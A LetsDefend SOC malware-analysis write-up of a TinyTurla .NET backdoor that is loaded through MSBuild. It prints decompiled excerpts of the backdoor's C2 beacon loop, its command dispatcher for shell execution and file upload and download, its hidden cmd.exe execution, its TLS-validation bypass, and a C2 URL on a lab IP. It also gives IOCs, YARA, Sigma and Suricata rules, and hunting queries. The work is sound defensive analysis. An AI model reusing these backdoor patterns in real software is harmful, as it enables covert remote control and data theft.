---
tags:
  - SOC
  - LetsDefend
  - blue-team
  - malware-analysis
  - tinyturla
  - turla-apt
  - backdoor
  - service-persistence
  - c2-https
  - dotnet-malware
  - msbuild-lolbas
  - tls-validation-bypass
  - sigma
  - yara
difficulty: Medium
platform: LetsDefend
date: 2026-05-08
status: Closed
sample_sha256: 42AC174027B45D5AF7DC8E91D5E3A69D42C4ABDFFE8AC7C740EBDF5168701E57
malware_family: TinyTurla (Turla APT)
verdict: Malicious
alert_id: LD-Malware-TinyTurla
---

# TinyTurla Backdoor — LetsDefend

## Summary

A .NET DLL backdoor sample attributed to the Turla APT (Russian state-sponsored, FSB Center 16) was analyzed via static reverse engineering. The sample is designed to be loaded by `MSBuild.exe` as a custom build task (T1127.001 trusted developer utility proxy execution), establishes HTTPS C2 to a hardcoded server, and supports four operator commands: shell execution via `cmd.exe`, beacon interval modification, victim-to-C2 file exfiltration, and C2-to-victim file write. The backdoor disables TLS certificate validation, allowing self-signed C2 infrastructure. All eight challenge questions were answered through pure static analysis in dnSpyEx with no dynamic detonation required.

---

## Sample Triage

| Field | Value |
|---|---|
| Filename | `challenge` (extension stripped) |
| Type | PE32 .NET DLL, managed code |
| Size | ~11 KB (0x2C00 bytes) |
| MD5 | `F7B288C74354FD09132E4A17DD33AF16` |
| SHA-256 | `42AC174027B45D5AF7DC8E91D5E3A69D42C4ABDFFE8AC7C740EBDF5168701E57` |
| CRC32 | `756FF787` |
| Compile timestamp | `2020-09-16 10:51:53 UTC` (PE header — attacker-controlled, treat as clue) |
| Assembly name | `3vhngj0p` (randomized) |
| Assembly version | `0.0.0.0` |
| Build mode | Debug (DisableOptimizations + EnableEditAndContinue flags) |
| Architecture | .NET managed, image base `0x10000000` |
| PDB | `3vhngj0p.pdb` (not present, randomized name) |
| Entry point | `_CorDllMain` (.NET runtime entry, not native `DllMain`) |

```bash
sha256sum challenge
md5sum challenge
file challenge
exiftool challenge
```

> [!warning]
> **Hash lookup before file upload.** Submitting a sample to VT publicly tells the attacker their payload is burned. Hash lookup leaks nothing. Lookup-first, upload-only-if-needed.

> [!note]
> **PE compile timestamps are attacker-controlled.** The 2020-09-16 timestamp predates the public Talos TinyTurla report (Sept 2021), which is plausible but also the kind of detail an attacker would forge for misdirection. Treat as evidence to corroborate, not ground truth.

---

## IOCs Extracted

| Indicator | Type | Source | Notes |
|---|---|---|---|
| `42AC174027B45D5AF7DC8E91D5E3A69D42C4ABDFFE8AC7C740EBDF5168701E57` | SHA-256 | This sample | — |
| `F7B288C74354FD09132E4A17DD33AF16` | MD5 | This sample | — |
| `192[.]168[.]31[.]10` | C2 IP | Static field initialization in `.cctor()` | RFC1918 — lab/training infrastructure, real samples use public IPs |
| `hxxp://192[.]168[.]31[.]10/config/php/index[.]php` | C2 URL | Constructed in `.cctor()` from `ip` field | PHP endpoint — Turla pattern |
| `?m=c&id=<id>` | URI parameter | C2 protocol | **C**ommand poll (beacon) |
| `?m=m&id=<id>` | URI parameter | C2 protocol | **M**essage / status report |
| `?m=f&id=<id>&n=<filename>` | URI parameter | C2 protocol | **F**ile transfer |
| `[<shell>]` | Command tag | `runCommand` dispatcher | Execute shell command |
| `[<sleep>]` | Command tag | `runCommand` dispatcher | Set beacon interval |
| `[<upload>]` | Command tag | `runCommand` dispatcher | C2 → victim file write |
| `[<download>]` | Command tag | `runCommand` dispatcher | Victim → C2 file exfil |
| `MSBuild.exe` | Process name | `Execute()` window-hide loop | LOTL execution vector |
| `download to server ok.` | String | `runCommand` success message | Distinctive YARA candidate |
| `set sleep time ok.` | String | `runCommand` success message | Distinctive YARA candidate |
| `upload ok.` | String | `runCommand` success message | Distinctive YARA candidate |
| `3vhngj0p` | Assembly name | PE metadata | Randomized build identifier |

> [!tip]
> **Defang URLs and IPs in writeups.** Same discipline as phishing IOCs - `hxxp://` and `[.]` cost nothing, prevent accidental clicks.

---

## Analysis Environment

| Component | Details |
|---|---|
| Host | LetsDefend cloud workstation |
| Static tools | dnSpyEx v6.1.8 (32-bit .NET), IDA Free (initial triage only) |
| Dynamic VM | Not used — pure static analysis |
| Network | N/A — sample never executed |
| Monitoring | N/A |

> [!important]
> **Dynamic analysis was not necessary for this sample.** Static analysis in dnSpyEx revealed the entire command dispatcher, C2 protocol, persistence mechanism, and execution vector. Detonation would have added zero analytical value while introducing risk (snapshot consumption, potential C2 tipoff if the IP had been a real one). Default to static; commit to dynamic only when static leaves unresolved questions.

---

## Static Analysis

### Step 1 — File Triage

Initial load in IDA Free incorrectly identified the file as `Binary file` (loaded raw bytes from offset 0x0 with no PE parsing). The Functions panel was empty. Diagnostic indicators that the file was a .NET PE rather than a native PE:

- Hex view showed `_CorDllMain` (the .NET runtime entry point) instead of native `DllMain`
- IDA attempted to fetch a PDB named `3vhngj0p.pdb` — randomized .NET dev artifact
- Image base `0x10000000` is the .NET DLL default base
- File started with `MZ` magic but the bulk of the binary was .NET metadata IDA cannot parse

```bash
file challenge
# Expected (after rename): PE32 executable (DLL) (GUI) Intel 80386 .NET assembly
```

> [!warning]
> **`_CorDllMain` is the .NET DLL entry point.** Native PEs use `DllMain`. Managed (.NET) DLLs use `_CorDllMain` — it hands execution to the CLR, which loads and JITs the IL bytecode containing the actual logic. IDA cannot decompile managed code. Pivot to dnSpy/ILSpy/dotPeek immediately.

> [!tip]
> **Tool selection follows file format.** When the questions reference Pascal-case method names (`RunShell`, `runCommand`, `Execute`, `HttpsPost`), the sample is almost certainly a managed-code binary — .NET, Java, or similar. Native C/C++ malware exposes mangled symbols or ordinal-only exports, not human-readable method names.

### Step 2 — Strings

Skipped as a primary analysis step. Once the file was confirmed as .NET, dnSpyEx provides decompiled C# directly — strings extraction was redundant. For a native PE, this step would have been the second move after triage.

### Step 3 — Imports / Exports

Visible in the dnSpyEx Assembly Explorer:

| Reference | Notable Items | Capability Inferred |
|---|---|---|
| `Microsoft.Build.Framework` | Base class for custom MSBuild tasks | **MSBuild execution vector** |
| `Microsoft.Build.Utilities.v4.0` | `Task` base class | **`Execute()` overrides MSBuild's task entry** |
| `mscorlib` | `System.Diagnostics.Process`, networking | Process spawn + HTTP |
| `System` | Threading, Encoding, Compression | Standard runtime |
| `Kernel32.dll` (P/Invoke) | `GetConsoleWindow` | Console window manipulation |
| `user32.dll` (P/Invoke) | `ShowWindow`, `FindWindow` | Window hide/show |

P/Invoke declarations:

```csharp
[DllImport("Kernel32.dll")]
private static extern IntPtr GetConsoleWindow();

[DllImport("user32.dll")]
private static extern bool ShowWindow(IntPtr hWnd, int nCmdShow);

[DllImport("user32.dll")]
private static extern IntPtr FindWindow(string lpClassName, string lpWindowName);
```

The combination of `Microsoft.Build.Utilities.v4.0` reference + `Execute()` marked `override` is the smoking gun for **MSBuild custom-task execution** as the delivery vector.

### Step 4 — Disassembly / Decompilation

Tool: dnSpyEx v6.1.8

Class inventory (`ClassExample` namespace):

| Method | Purpose |
|---|---|
| `.cctor()` | Static constructor — initializes `ip` and `url` fields |
| `ClassExample()` | Instance constructor |
| `Execute()` | MSBuild task entry point — main loop + window hide thread |
| `runCommand()` | C2 beacon and command dispatcher |
| `RunShell(string)` | Spawns `cmd.exe /c <command>` and captures output |
| `HttpsGet(string)` | HTTP GET to C2 (note: HTTPS in name, but C2 URL is plain HTTP) |
| `HttpsPost(string, string)` | HTTP POST to C2 with TLS validation bypass |
| `OutputHandler` | Captures stdout/stderr from spawned shell, ships to C2 |
| `Compress` / `Decompress` | Wraps payloads before base64 encoding |
| `GetSubstringByString` | Helper — extracts parameter from `[{...}]` markers |
| `GetConsoleWindow` / `ShowWindow` / `FindWindow` | Win32 P/Invoke |

Static fields:

| Field | Type | Purpose |
|---|---|---|
| `ip` | string | C2 IP address |
| `url` | string | C2 URL (constructed from `ip` + path) |
| `id` | string | Victim identifier |
| `nsleepTime` | int | Beacon interval (seconds) |

> [!tip]
> **Class fields telegraph the architecture.** Seeing `id`, `ip`, `url`, `nsleepTime` as fields revealed the C2 architecture before any method body was read: identify with `id`, beacon to `url`, sleep `nsleepTime` between beacons. The four-field declaration captures the entire backdoor pattern.

#### `Execute()` — MSBuild task entry point

```csharp
public override bool Execute()
{
    try
    {
        IntPtr consoleWindow = ClassExample.GetConsoleWindow();
        ClassExample.ShowWindow(consoleWindow, 0);    // SW_HIDE — hide own console
        new Thread(delegate()
        {
            try
            {
                for (;;)
                {
                    Thread.Sleep(200);
                    foreach (Process process in Process.GetProcesses())
                    {
                        if (process.MainWindowTitle.Contains("MSBuild.exe"))
                        {
                            IntPtr mainWindowHandle = process.MainWindowHandle;
                            ClassExample.ShowWindow(mainWindowHandle, 0);    // SW_HIDE
                        }
                    }
                }
            }
            catch { }
        })
        { IsBackground = true }.Start();
    }
    catch { }
    for (;;)
    {
        try
        {
            this.runCommand();
            Thread.Sleep(1000 * this.nsleepTime);
        }
        catch { }
    }
}
```

Two background activities:
1. Continuous (200ms) loop hiding any window with title containing `MSBuild.exe`
2. Infinite C2 beacon loop calling `runCommand()` every `nsleepTime` seconds

#### `runCommand()` — C2 dispatcher (abridged)

```csharp
HttpWebResponse httpWebResponse = this.HttpsPost(ClassExample.url + "?m=c&id=" + this.id, string.Empty);
// ... reads response, splits on \n, base64-decodes, decompresses each entry ...

if (text2.Contains("[<shell>]"))         { this.RunShell(subParm); }
else if (text2.Contains("[<sleep>]"))    { this.nsleepTime = int.Parse(subParm); }
else if (text2.Contains("[<upload>]"))   { /* C2 → victim: HttpsGet then File.WriteAllBytes */ }
else if (text2.Contains("[<download>]")) { /* victim → C2: File.ReadAllBytes then HttpsPost */ }
```

Each command spawns its own thread, so multiple commands can run concurrently.

#### `RunShell(string)` — shell execution

```csharp
process.StartInfo.FileName = Environment.GetEnvironmentVariable("SystemRoot") + "\\System32\\cmd.exe";
process.StartInfo.Arguments = "/c " + shellcommand;
process.StartInfo.UseShellExecute = false;
process.StartInfo.RedirectStandardInput = true;
process.StartInfo.RedirectStandardOutput = true;
process.StartInfo.RedirectStandardError = true;
process.StartInfo.CreateNoWindow = true;
process.ErrorDataReceived += this.OutputHandler;
process.OutputDataReceived += this.OutputHandler;
```

Spawns `cmd.exe /c <command>` with no window, captures output via `OutputHandler` callback for shipment to C2.

#### `HttpsPost` — POST helper with TLS validation bypass

```csharp
ServicePointManager.ServerCertificateValidationCallback = ((object obj, X509Certificate certificate, X509Chain chain, SslPolicyErrors errors) => true);
HttpWebRequest httpWebRequest = (HttpWebRequest)WebRequest.Create(strUrl);
httpWebRequest.KeepAlive = false;
httpWebRequest.ProtocolVersion = HttpVersion.Version10;
httpWebRequest.Method = "POST";
httpWebRequest.ContentType = "application/x-www-form-urlencoded";
```

The lambda returning `true` accepts any TLS certificate including self-signed and expired. Forces HTTP/1.0. No keepalive. Misleading content-type (body is base64 of compressed binary, not form data).

### Step 5 — Configuration Extraction

Static constructor literal:

```csharp
static ClassExample()
{
    ClassExample.ip = "192.168.31.10";
    ClassExample.url = "http://" + ClassExample.ip + "/config/php/index.php";
}
```

Extracted config:

| Field | Value |
|---|---|
| C2 IP | `192.168.31.10` (RFC1918 — lab artifact) |
| C2 URL | `http://192.168.31.10/config/php/index.php` |
| Beacon interval | `nsleepTime` field, set dynamically by `[<sleep>]` command (no default visible) |
| Victim ID | `id` field (initialization not visible in available decompilation; likely set in instance constructor or first beacon) |

The IP-then-URL construction pattern (rather than hardcoded full URL) suggests modular intent — possible future support for runtime IP modification, or reuse of the IP for non-HTTP communication channels.

### Step 6 — capa / YARA / TLSH

Not run during analysis. Recommended follow-up to enrich the writeup:

```bash
capa challenge
yara -r ~/yara-rules/ challenge
tlsh -f challenge
```

---

## Capabilities (MITRE ATT&CK Mapping)

| Tactic | Technique | ID | Evidence |
|---|---|---|---|
| Execution | Command and Scripting Interpreter: Windows Command Shell | T1059.003 | `RunShell` spawns `cmd.exe /c <cmd>` |
| Execution | System Services: Service Execution | T1569.002 | (Original Turla variant — service-based; this sample uses MSBuild instead) |
| Execution | Trusted Developer Utilities Proxy Execution: MSBuild | T1127.001 | `Execute()` overrides `Microsoft.Build.Utilities.Task.Execute`; MSBuild project files load this DLL as a custom task |
| Defense Evasion | Hide Artifacts: Hidden Window | T1564.003 | `ShowWindow(handle, 0)` hides MSBuild and console windows |
| Defense Evasion | Subvert Trust Controls: Install Root Certificate | T1553 (related) | `ServerCertificateValidationCallback` returns true for any cert — bypasses TLS validation rather than installing a cert, but functionally equivalent |
| Defense Evasion | Masquerading | T1036 | URL path `/config/php/index.php` blends with generic web traffic; HTTP/1.0 + form-urlencoded content-type misdirection |
| Command and Control | Application Layer Protocol: Web Protocols | T1071.001 | HTTP POST/GET to C2 |
| Command and Control | Data Encoding: Standard Encoding | T1132.001 | Base64 encoding of payloads |
| Command and Control | Data Obfuscation | T1001 | Compression layer wrapping base64 payloads |
| Exfiltration | Exfiltration Over C2 Channel | T1041 | `[<download>]` command sends victim files to C2 over the same HTTP channel |
| Ingress Tool Transfer | Ingress Tool Transfer | T1105 | `[<upload>]` command writes attacker-supplied files to victim disk |

---

## Attack / Capability Chain

```
MSBuild project file (.xml/.csproj) drops on disk
  → MSBuild.exe loads project → instantiates ClassExample as custom task
    → Execute() invoked by MSBuild Task framework
      → ShowWindow(SW_HIDE) on own console
      → Background thread: poll for MSBuild.exe windows, hide them
      → Infinite loop: runCommand() every nsleepTime seconds
        → POST to http://192.168.31.10/config/php/index.php?m=c&id=<id>
          → Response: base64+compressed command stream, newline-delimited
            → Per command, dispatch on tag:
                [<shell>]    → cmd.exe /c <cmd>, output back via HttpsPost(?m=m)
                [<sleep>]    → adjust beacon interval
                [<upload>]   → HttpsGet(?m=f) → decompress → File.WriteAllBytes
                [<download>] → File.ReadAllBytes → compress → HttpsPost(?m=f)
```

---

## Verdict & Reasoning

**Verdict:** Malicious — backdoor with HTTPS-name/HTTP-actual C2.
**Family attribution:** TinyTurla (Turla APT) — confidence: medium-high.

Evidence chain:
1. `Execute()` overrides `Microsoft.Build.Utilities.Task.Execute` — designed for MSBuild LOTL execution
2. Hardcoded C2 with command-tag dispatcher matching documented TinyTurla protocol patterns (`[<shell>]`, `[<sleep>]`, file transfer commands)
3. TLS certificate validation deliberately bypassed (`ServerCertificateValidationCallback => true`)
4. Class architecture (id/ip/url/nsleepTime fields, base64+compress encoding, single-letter URI parameters) matches public Talos TinyTurla writeups
5. PE timestamp (Sept 2020) plausible for pre-disclosure Turla tooling
6. RFC1918 C2 IP suggests lab/training variant of the family rather than in-the-wild sample, but architectural fingerprint is consistent

Confidence is medium-high rather than high because the sample is a `.cctor`-customized variant with placeholder class name `ClassExample` and lab IP — possibly a teaching artifact built from leaked or reconstructed TinyTurla source rather than an in-the-wild capture.

---

## Containment & Response

| Action | Reason | Where executed |
|---|---|---|
| Block sample SHA-256 hash | Prevent execution if delivered through other channel | EDR / AV |
| Block C2 IP `192.168.31.10` | Sever beacons (sample-specific; for real samples, swap in actual public IP) | Perimeter firewall |
| Block C2 URL pattern `*/config/php/index.php?m=[cmf]&id=*` | Defense-in-depth at proxy | Web proxy |
| Hunt for MSBuild.exe with abnormal command lines | Find LOTL execution attempts | EDR query / SIEM |
| Hunt for unsigned/randomized DLLs in `%TEMP%`, `%APPDATA%`, `\Users\Public\` | Find dropped TinyTurla payloads | EDR query |
| Hunt for HTTP/1.0 POST with form-urlencoded content-type to non-standard PHP endpoints | Find C2 traffic in proxy logs | SIEM / NDR |
| Hunt for processes calling `ServicePointManager.ServerCertificateValidationCallback` | Find TLS validation bypass attempts (requires runtime instrumentation) | EDR with .NET runtime hooks |
| If found: isolate host, capture memory, forensic image, MSBuild project artifact recovery | IR escalation | EDR / IR team |

---

## Detection Engineering

### YARA rule

```yara
rule TinyTurla_DotNet_MSBuild_Variant
{
    meta:
        author = "Larry P"
        date = "2026-05-08"
        description = "Detects TinyTurla .NET DLL variant designed for MSBuild custom-task execution"
        sample_sha256 = "42AC174027B45D5AF7DC8E91D5E3A69D42C4ABDFFE8AC7C740EBDF5168701E57"
        reference = "https://blog.talosintelligence.com/tinyturla/"
        mitre = "T1127.001, T1059.003, T1071.001"

    strings:
        $cmd_shell    = "[<shell>]"     ascii wide
        $cmd_sleep    = "[<sleep>]"     ascii wide
        $cmd_upload   = "[<upload>]"    ascii wide
        $cmd_download = "[<download>]"  ascii wide

        $msg_dl_ok    = "download to server ok." ascii wide
        $msg_sleep_ok = "set sleep time ok."     ascii wide
        $msg_ul_ok    = "upload ok."             ascii wide

        $uri_cmd      = "?m=c&id=" ascii wide
        $uri_msg      = "?m=m&id=" ascii wide
        $uri_file     = "?m=f&id=" ascii wide

        $msbuild_ref  = "Microsoft.Build.Utilities" ascii wide
        $msbuild_hide = "MSBuild.exe"               ascii wide

        $tls_bypass   = "ServerCertificateValidationCallback" ascii wide

    condition:
        uint16(0) == 0x5A4D                // PE magic
        and filesize < 100KB               // TinyTurla is intentionally small
        and 3 of ($cmd_*)                  // Multiple command tags
        and 2 of ($uri_*)                  // Multiple C2 URI patterns
        and ($msbuild_ref or $msbuild_hide)
}
```

Rule rationale: The `[<...>]` command-tag format is unusual outside this malware family. Combining 3 command tags + 2 URI patterns + an MSBuild reference produces a highly specific signature with minimal false-positive surface. The filesize cap excludes large benign assemblies that might happen to contain `MSBuild.exe` as a string.

### Sigma rule — MSBuild abuse detection

```yaml
title: MSBuild Executing Suspicious Project File from Non-Developer Path
id: <generate uuid>
status: experimental
description: |
  Detects MSBuild.exe execution with project files in user-writable temp/AppData/Public
  directories, or launched by non-developer parent processes. MSBuild can compile and
  execute inline C# code in XML/csproj files (T1127.001), used by Turla, FIN7, Cobalt
  Group, and various ransomware operators for trusted-binary code execution.
references:
  - https://attack.mitre.org/techniques/T1127/001/
  - https://lolbas-project.github.io/lolbas/Binaries/Msbuild/
  - https://blog.talosintelligence.com/tinyturla/
author: Larry P
date: 2026-05-08
logsource:
  product: windows
  category: process_creation
detection:
  selection_image:
    Image|endswith: '\MSBuild.exe'
  selection_suspicious_path:
    CommandLine|contains:
      - '\Users\Public\'
      - '\AppData\Local\Temp\'
      - '\AppData\Roaming\'
      - '\ProgramData\'
      - '\Windows\Temp\'
  selection_suspicious_parent:
    ParentImage|endswith:
      - '\cmd.exe'
      - '\powershell.exe'
      - '\pwsh.exe'
      - '\wscript.exe'
      - '\cscript.exe'
      - '\winword.exe'
      - '\excel.exe'
      - '\outlook.exe'
      - '\mshta.exe'
  filter_dev:
    ParentImage|contains:
      - '\Visual Studio\'
      - '\devenv.exe'
      - '\JetBrains\'
  condition: selection_image and (selection_suspicious_path or selection_suspicious_parent) and not filter_dev
falsepositives:
  - Custom build scripts run from non-standard directories
  - CI/CD agents that don't match the dev-tool filter
level: high
tags:
  - attack.execution
  - attack.t1127.001
  - attack.defense_evasion
```

### Suricata network signature — TinyTurla C2 beacon

```
alert http $HOME_NET any -> $EXTERNAL_NET any (msg:"TinyTurla C2 beacon (URI pattern)"; \
    flow:established,to_server; \
    http.method; content:"POST"; \
    http.uri; pcre:"/\?m=[cmf]&id=/"; \
    http.user_agent; content:!"Mozilla"; \
    http.protocol; content:"HTTP/1.0"; \
    classtype:trojan-activity; sid:9000001; rev:1;)

alert http $HOME_NET any -> $EXTERNAL_NET any (msg:"TinyTurla C2 endpoint pattern"; \
    flow:established,to_server; \
    http.uri; content:"/config/php/index.php"; \
    http.uri; pcre:"/\?m=[cmf]&id=/"; \
    classtype:trojan-activity; sid:9000002; rev:1;)
```

The first rule catches the URI parameter pattern (`?m=c&id=`, `?m=m&id=`, `?m=f&id=`) combined with HTTP/1.0 protocol — both unusual in modern legitimate web traffic. The second rule is more specific to this sample's URL path. The combination provides defense in depth.

> [!important]
> **Detection layers, not detection points.** YARA catches the file at rest. Sigma catches MSBuild abuse at process-creation time. Suricata catches the C2 beacon on the wire. Adversaries rotate one layer at a time — they re-pack the binary, change the parent process, or rotate C2 infrastructure — but rotating all three simultaneously is expensive. A SOC running all three forces the adversary to make every change at once, which is detectable.

---

## Hunting Queries

### Microsoft Defender / Sentinel KQL

```kql
// Find this exact sample
DeviceFileEvents
| where SHA256 == "42AC174027B45D5AF7DC8E91D5E3A69D42C4ABDFFE8AC7C740EBDF5168701E57"
| project Timestamp, DeviceName, FileName, FolderPath, InitiatingProcessFileName

// Find MSBuild abuse pattern
DeviceProcessEvents
| where FileName =~ "MSBuild.exe"
| where ProcessCommandLine has_any (".xml", ".csproj")
| where InitiatingProcessFolderPath !contains "Visual Studio"
| where InitiatingProcessFolderPath !contains "JetBrains"
| where ProcessCommandLine has_any (
    @"\AppData\Local\Temp\",
    @"\AppData\Roaming\",
    @"\Users\Public\",
    @"\ProgramData\",
    @"\Windows\Temp\"
  )
| project Timestamp, DeviceName, ProcessCommandLine, InitiatingProcessFileName, InitiatingProcessFolderPath

// Find C2 beacon traffic
DeviceNetworkEvents
| where RemoteUrl has_any ("?m=c&id=", "?m=m&id=", "?m=f&id=")
| project Timestamp, DeviceName, RemoteUrl, RemoteIP, InitiatingProcessFileName

// Find MSBuild making outbound HTTP — strong anomaly signal
DeviceNetworkEvents
| where InitiatingProcessFileName =~ "MSBuild.exe"
| where ActionType == "ConnectionSuccess"
| project Timestamp, DeviceName, RemoteIP, RemoteUrl, RemotePort, InitiatingProcessCommandLine
```

### Splunk SPL

```spl
index=edr SHA256="42AC174027B45D5AF7DC8E91D5E3A69D42C4ABDFFE8AC7C740EBDF5168701E57"
| stats count by host, file_name, file_path

index=edr Image="*\\MSBuild.exe" (CommandLine="*\\AppData\\*" OR CommandLine="*\\Temp\\*" OR CommandLine="*\\ProgramData\\*")
  ParentImage!="*Visual Studio*" ParentImage!="*JetBrains*"
| stats count by host, ParentImage, CommandLine

index=proxy (uri="*?m=c&id=*" OR uri="*?m=m&id=*" OR uri="*?m=f&id=*")
| stats count by src, dest, uri, http_user_agent
```

---

## Key Concepts

**MSBuild as Living-Off-the-Land execution (T1127.001)**
`MSBuild.exe` is the Microsoft Build Engine — a legitimate signed Microsoft binary used to compile `.csproj` files into executables. MSBuild can also compile and execute inline C# code embedded inside XML project files at runtime, in-memory, with no separate executable on disk. Because MSBuild is signed and ships as part of .NET Framework / Visual Studio, AppLocker and WDAC default rules typically allow it. APT actors including Turla, FIN7, Cobalt Group, and various ransomware operators use this technique for trusted-binary code execution. Detection requires looking at *how* MSBuild is being invoked (parent process, command-line arguments, project file path) rather than blocking the binary itself.

**TLS certificate validation bypass as malware indicator**
Legitimate applications that need to talk to internal servers either pin specific certificates or trust an internal CA. They don't blanket-accept any certificate. The TinyTurla sample uses `ServicePointManager.ServerCertificateValidationCallback = (...) => true;` — a lambda that returns `true` for every certificate evaluation. This allows the C2 server to use self-signed, expired, or wrong-hostname certificates. Operationally it lets the attacker stand up infrastructure quickly without certificate provisioning. For defenders, code patterns that disable TLS validation are detectable in static analysis, code review of executable binaries via .NET reflection, and runtime memory inspection by EDRs that hook .NET runtime APIs.

**Single-letter URL parameter values as C2 fingerprint**
TinyTurla's C2 protocol uses `?m=c`, `?m=m`, `?m=f` — single-letter values for the `m` parameter. Single-character query string values are rare in legitimate web applications, which typically use descriptive parameter values (`?action=login`, `?type=user`). The single-letter pattern combined with a fixed parameter name (`m`) and a victim ID parameter (`id`) is a distinctive network-layer fingerprint. Suricata/Snort signatures using `pcre:"/\?m=[cmf]&id=/"` catch the pattern with low false-positive rate.

**HTTP/1.0 in the wild as anomaly signal**
`HttpWebRequest.ProtocolVersion = HttpVersion.Version10` forces HTTP/1.0. Modern legitimate web traffic is HTTP/1.1 or HTTP/2/3. A POST request explicitly using HTTP/1.0 is a network-layer detection signal in itself. Combined with `KeepAlive = false` and a misleading `application/x-www-form-urlencoded` content-type wrapping base64+compressed binary, the HTTP fingerprint is highly distinctive.

**Static-before-dynamic methodology**
Static analysis is silent and reproducible. It revealed the entire command dispatcher, C2 protocol, persistence mechanism, and execution vector for this sample without any risk. Dynamic analysis would have required a clean VM snapshot, network isolation (or simulation via INetSim/Fakenet-NG), and would have potentially tipped the C2 operator — for zero additional analytical insight in this case. Default to static; commit to dynamic only when static leaves unresolved questions like runtime decryption, anti-analysis branches, or randomized behavior.

**Tool selection follows file format**
The initial attempt to load the sample in IDA Free as a binary file produced an empty Functions panel and unparsed bytes. The diagnostic indicators (`_CorDllMain` entry, randomized PDB name, image base 0x10000000, .NET metadata streams) revealed the file as a managed-code .NET DLL. dnSpyEx decompiled the entire sample to readable C# in seconds. Picking the right tool for the file format is the highest-leverage decision in malware analysis — the wrong tool can burn hours producing nothing.

**Class fields telegraph architecture**
Reading the four static fields (`id`, `ip`, `url`, `nsleepTime`) at the bottom of the dnSpy class tree revealed the entire backdoor pattern before any method body was read. Field declarations are a higher-density form of intent than method bodies — they show what state the code maintains, which implies what operations the code supports. Skim fields first, then read methods.

---

## Lessons Learned

1. **Static before dynamic, always.** Static is free, silent, and catches more than people credit it for. This entire sample's behavior was extracted without ever running the binary. Form hypotheses from static; commit to dynamic only when static leaves unresolved questions.
2. **Tool selection follows file format.** When IDA loaded the file as `Binary file` instead of PE, the diagnostic signal (`_CorDllMain` in hex view) said "this is .NET, switch tools." Recognizing that signal saved hours of fighting with IDA. Native PE → IDA/Ghidra/Binary Ninja. .NET → dnSpy/ILSpy/dotPeek. Java → JD-GUI/Procyon. Right tool for right format.
3. **Class fields telegraph architecture.** Fields reveal what state the code maintains, which implies what operations exist. Read the field list before the method bodies — five seconds of orientation saves five minutes of method-by-method exploration.
4. **PE timestamps are attacker-controlled.** Treat them as evidence to compare against other indicators, never as ground truth.
5. **Hash-lookup-before-upload.** Public submission burns targeted samples. Lookup is passive; upload is permanent. Default to lookup.
6. **Single-letter URL parameters are a C2 fingerprint.** Most legitimate web apps use descriptive parameter values. Single-character `?m=c` style parameters are rare enough in legitimate traffic to be a high-signal detection feature on the wire.
7. **TLS validation bypass is a strong malware indicator.** Legit apps either pin certs or trust internal CAs. They don't accept any cert. Lambdas returning `true` from `ServerCertificateValidationCallback` are detectable in static analysis and a meaningful detection pivot.
8. **Detection layers, not detection points.** YARA catches files at rest. Sigma catches process patterns at runtime. Suricata catches C2 on the wire. A SOC running all three forces the adversary to rotate everything simultaneously — expensive for them, observable for the defender.
9. **Transcription discipline matters.** A one-digit IP error during answer entry would, in a real SOC, mean the wrong IP gets blocked and real C2 traffic continues. Copy-paste IOCs even when typing seems faster. The cost of being wrong is asymmetric.

---

## Tools Used

| Tool | Purpose |
|---|---|
| `file` / `exiftool` | File type and metadata triage |
| `sha256sum` / `md5sum` | Hashing for VT lookup |
| IDA Free 8.x | Initial PE triage (insufficient for .NET decompilation) |
| **dnSpyEx v6.1.8** | Primary static analysis tool — decompiled all .NET methods to readable C# |
| Notepad / hex viewer | Confirmed `MZ` magic when IDA failed to parse |
| VirusTotal | Hash lookup for prior submissions |
| MITRE ATT&CK Navigator | Technique mapping reference |

---

*LetsDefend — TinyTurla Backdoor | Verdict: Malicious | Family: TinyTurla (Turla APT)*
